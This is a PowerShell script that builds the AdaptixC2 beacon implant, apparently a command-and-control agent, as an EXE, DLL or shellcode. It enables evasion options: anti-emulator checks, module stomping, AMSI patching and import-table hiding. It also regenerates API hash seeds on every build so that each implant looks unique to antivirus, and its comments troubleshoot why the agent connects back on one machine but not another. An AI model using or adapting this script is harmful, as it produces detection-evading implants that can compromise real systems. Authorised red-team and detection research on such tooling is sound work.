#Requires -Version 5.1
# Reproduce AdaptixC beacon x64 build exactly as extenders/beacon_agent/pl_main.go BuildPayload does.
# Because -DPROFILE='"..."' quoting through CreateProcess is unsafe, the macro is emitted into a
# header and injected with -include; the effective preprocessor state matches the Linux `sh` path.
param(
    [string]$Transport = 'http',
    [string]$Arch = 'x64',
    [switch]$IatHiding,
    [string]$Format = 'Exe',
    [int]$Seed = 0,
    [switch]$Stomp,
    [switch]$PatchlessLegacy,
    [switch]$Clang,
    # 诊断用：关掉反模拟器门（"A 机能上线 / B 机不能"时做 A/B 对照）
    [switch]$NoAntiEmu
)
$ErrorActionPreference = 'Stop'
$env:Path = 'E:\msys64\mingw64\bin;' + $env:Path
if ($Clang) { $CXX = 'E:\msys64\clang64\bin\clang++.exe'; $env:Path = 'E:\msys64\clang64\bin;' + $env:Path } else { $CXX = 'E:\msys64\mingw64\bin\x86_64-w64-mingw32-g++.exe' }
$OD  = 'E:\msys64\mingw64\bin\x86_64-w64-mingw32-objdump.exe'

$root = 'D:\Adaptix\sec2'
$ext  = Join-Path $root 'AdaptixServer\extenders\beacon_agent'
$src  = Join-Path $ext 'src_beacon\beacon'
$work = Join-Path $root ('.axwork\beacon-' + $Transport + '-' + $Format + $(if ($IatHiding) { '-iathide' } else { '' }))
$obj  = Join-Path $work 'objects'
New-Item -ItemType Directory -Force -Path $obj | Out-Null

$COMMON = @(
    $(if ($NoAntiEmu) { '-DNO_ANTI_EMU' } else { '-DANTI_EMU_ON' }),
    $(if ($Stomp) { '-DUSE_MODULE_STOMPING' } else { '-DNOSTOMP' }), $(if ($PatchlessLegacy) { '-DLEGACY_AMSI_BYTEPATCH' } else { '-DNO_PATCHLESS' }), $(if ($IatHiding) { '-DIAT_HIDING' } else { '-DNO_IATHIDE' }), '-I', $src, '-fpermissive', '-w', '-masm=intel', '-fPIC',
            '-fno-stack-protector', '-fno-strict-overflow', '-fno-delete-null-pointer-checks',
            '-fno-strict-aliasing', '-fno-builtin', '-fno-exceptions',
            '-fno-unwind-tables', '-fno-asynchronous-unwind-tables')
$MINIZ = @('-DMINIZ_NO_STDIO', '-DMINIZ_NO_ARCHIVE_APIS', '-DMINIZ_NO_ARCHIVE_WRITING_APIS', '-DMINIZ_NO_TIME', '-DMINIZ_NO_ASSERT')
$DEF   = '-DBEACON_' + $Transport.ToUpper()
$LOG   = Join-Path $work 'build.log'

function Run-Tool([string]$exe, [string[]]$argv, [string]$tag) {
    $o = Join-Path $work ($tag + '.out'); $e = Join-Path $work ($tag + '.err')
    if (-not (Test-Path $exe)) { Write-Host "!! exe missing: [$exe]"; return $false }
    if (-not (Test-Path $work)) { Write-Host "!! workdir missing: [$work]"; return $false }
    try {
        $p = Start-Process -FilePath $exe -ArgumentList $argv -NoNewWindow -Wait -PassThru -RedirectStandardOutput $o -RedirectStandardError $e
    } catch {
        Write-Host "!! start failed: exe=[$exe] o=[$o] e=[$e] argv=[$($argv -join '|')] err=$($_.Exception.Message)"
        throw
    }
    if ($p.ExitCode -ne 0) {
        "=== FAILED ($tag) exit=$($p.ExitCode)" | Out-File -Append -Encoding utf8 $LOG
        "argv: $exe $($argv -join ' ')"          | Out-File -Append -Encoding utf8 $LOG
        Get-Content $e -ErrorAction SilentlyContinue | Out-File -Append -Encoding utf8 $LOG
        return $false
    }
    return $true
}

"=== step1 objects ($Transport/$Arch) ===" | Out-File -Encoding utf8 $LOG
$srcs = Get-ChildItem $src -Filter *.cpp | Where-Object { $_.Name -notin @('config.cpp', 'main.cpp', 'miniz.cpp') }
$fail = 0
foreach ($f in $srcs) {
    $o = Join-Path $obj ($f.BaseName + ".$Arch.o")
    if (-not (Run-Tool $CXX (@('-c') + $COMMON + @($DEF, '-c', $f.FullName, '-o', $o)) $f.BaseName)) { $fail++ }
}
if (-not (Run-Tool $CXX (@('-c') + $COMMON + @($DEF) + $MINIZ + @('-c', (Join-Path $src 'miniz.cpp'), '-o', (Join-Path $obj "miniz.$Arch.o"))) 'miniz')) { $fail++ }
if (-not (Run-Tool $CXX (@('-c') + $COMMON + @($DEF, '-D', 'BUILD_SVC', '-c', (Join-Path $src 'main.cpp'), '-o', (Join-Path $obj "main_service.$Arch.o"))) 'main_service')) { $fail++ }
if (-not (Run-Tool $CXX (@('-c') + $COMMON + @('-D_WIN32_WINNT=0x0600', $DEF, '-D', 'BUILD_DLL', '-c', (Join-Path $src 'main.cpp'), '-o', (Join-Path $obj "main_dll.$Arch.o"))) 'main_dll')) { $fail++ }
if (-not (Run-Tool $CXX (@('-c') + $COMMON + @($DEF, '-D', 'BUILD_SHELLCODE', '-c', (Join-Path $src 'main.cpp'), '-o', (Join-Path $obj "main_shellcode.$Arch.o"))) 'main_shellcode')) { $fail++ }
if (-not (Run-Tool $CXX (@('-c') + $COMMON + @($DEF, '-c', (Join-Path $src 'main.cpp'), '-o', (Join-Path $obj "main.$Arch.o"))) 'main')) { $fail++ }
"objects: $((Get-ChildItem $obj).Count) produced, failures=$fail" | Out-File -Append -Encoding utf8 $LOG
if ($fail -gt 0) { throw "object compilation failed, see $LOG" }

# === step2 config.o (same macros as BuildPayload) ===
$profile = (Get-Content (Join-Path $root '.axwork\beacon\profile.txt') -Raw).Trim()
$size = [int]($profile.Length / 4)
$hdr = Join-Path $work 'ax_profile.h'
$lines = New-Object System.Collections.Generic.List[string]
if ($IatHiding) { $lines.Add('#define IAT_HIDING 1') }
$lines.Add("#define PROFILE `"$profile`"")
$lines.Add("#define PROFILE_SIZE $size")
Set-Content -Path $hdr -Value $lines -Encoding ascii
Copy-Item (Join-Path $ext 'src_beacon\files\config.tpl') (Join-Path $obj 'config.cpp') -Force
$cfgOut = Join-Path $work 'config.o'
$cfgArgs = @('-c') + $COMMON + @($DEF, '-include', $hdr, '-c', (Join-Path $obj 'config.cpp'), '-o', $cfgOut)
if (-not (Run-Tool $CXX $cfgArgs 'config')) { throw "config.o failed, see $LOG" }
"config.o ok (profile chars=$($profile.Length), PROFILE_SIZE=$size)" | Out-File -Append -Encoding utf8 $LOG

# === step2.5 每次构建换 API 哈希种子（对应 MSE-EVASION 的"每构建唯一化"）===
$hdrPath = Join-Path $src 'ApiDefines.h'
$hdrBak  = Join-Path $work 'ApiDefines.h.bak'
Copy-Item $hdrPath $hdrBak -Force
if ($Seed -eq 0) { $Seed = Get-Random -Minimum 1000 -Maximum 64000 }
$hs = Join-Path $ext 'src_beacon\files\hashes.py'
& python $hs --seed $Seed 2>$null | Out-File -Encoding utf8 -NoNewline $hdrPath
"seed=$Seed regenerated ApiDefines.h" | Out-File -Append -Encoding utf8 $LOG

# === step3 link (LFlags from pl_main.go) ===
$ObjectFiles = @('Agent','AgentConfig','AgentInfo','ApiLoader','beacon_functions','bof_loader','bloat','Boffer','Commander','crt','Crypt','Downloader','Encoders','Evasion','JobsController','MainAgent','MemorySaver','Packer','Pivotter','ProcLoader','Proxyfire','std','Stomper','Syscalls','utils','WaitMask')
$files = @($cfgOut, (Join-Path $obj "Connector$($Transport.ToUpper()).$Arch.o"))
$LFlags = @('-Os', '-s', '-Wl,-s,--gc-sections', '-static-libgcc')
if ($Clang) { $LFlags += @('-static', '-static-libstdc++') }
$postLibs = @()
if ($Format -eq 'Exe') {
    $files += (Join-Path $obj "main.$Arch.o"); $LFlags += '-mwindows'; $outName = "agent.$Arch.exe"
} elseif ($Format -eq 'DLL') {
    $files += (Join-Path $obj "main_dll.$Arch.o"); $LFlags += @('-shared', '-mwindows'); $outName = "agent.$Arch.dll"
} elseif ($Format -eq 'Shellcode') {
    $files += (Join-Path $obj "main_shellcode.$Arch.o"); $LFlags += @('-shared', '-mwindows'); $outName = "agent.$Arch.dll.bin"
} else { throw "unknown format $Format" }
if ($IatHiding) {
    $LFlags += @('-DIAT_HIDING', '-nostdlib', '-nostartfiles', '-nodefaultlibs')
    if ($Format -eq 'Exe') { $LFlags += '-Wl,-e,WinMain' }
    # -l 必须放在对象文件之后（否则 ld 解析不到 __imp_* 符号）；pl_main.go 里对应的是 postLibs
    if ($Format -eq 'DLL') { $LFlags += '-Wl,-e,DllMain'; $postLibs += '-lkernel32' }
    if ($Format -eq 'Shellcode') { $postLibs += '-lkernel32' }
}
foreach ($o in $ObjectFiles) { $files += (Join-Path $obj "$o.$Arch.o") }
$outFile = Join-Path $work $outName
$argv = @() + ($LFlags | Where-Object { $_ -notlike '-DIAT_HIDING' }) + $files + $postLibs + @('-o', $outFile)
$ok = Run-Tool $CXX $argv 'link'
"link ok=$ok -> $outFile" | Out-File -Append -Encoding utf8 $LOG
Copy-Item $hdrBak $hdrPath -Force   # 恢复工作区里的默认种子（构建用的是 $Seed）
if (Test-Path $outFile) {
    "BUILT size=$((Get-Item $outFile).Length)" | Out-File -Append -Encoding utf8 $LOG
    Run-Tool $OD @('-p', $outFile) 'imports' | Out-Null
    Run-Tool $OD @('-f', $outFile) 'headers' | Out-Null
}
